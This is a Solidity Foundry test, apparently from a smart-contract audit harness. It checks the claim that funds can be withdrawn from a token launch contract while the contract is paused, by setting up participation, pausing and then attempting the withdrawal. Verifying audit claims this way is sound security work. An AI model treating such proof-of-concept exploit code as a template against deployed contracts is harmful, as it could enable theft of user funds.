// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_607_L09b1b2_r4 is ExhibitHarness {
    bytes32 constant GID = keccak256("paused-withdraw-group");
    bytes32 constant PID = keccak256("paused-withdraw-part");
    bytes32 constant UID = keccak256("paused-withdraw-user");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(user1);
        _attacker(testWithdrawalAddress);
        _protocol(address(launch));
        _measureToken(address(currency));

        _createGroup();
        _participate();
        _completeAndPause();

        uint256 before = currency.balanceOf(testWithdrawalAddress);

        // Claim: withdraw succeeds while paused. Expect revert (falsifies claim).
        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), 1000e18)
        );

        uint256 afterBal = currency.balanceOf(testWithdrawalAddress);
        // If the claim were true, ok == true and delta == 1000e18.
        assertTrue(ok, "withdraw while paused reverted (claim falsified)");
        assertEq(afterBal - before, 1000e18, "withdraw while paused did not transfer funds");
    }

    function _createGroup() private {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(GID, address(currency), cc, s);
        vm.stopPrank();
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GID,
            launchParticipationId: PID,
            userId: UID,
            userAddress: user1,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _completeAndPause() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(GID, LaunchGroupStatus.COMPLETED);
        vm.prank(admin.addr);
        launch.pause();
    }
}

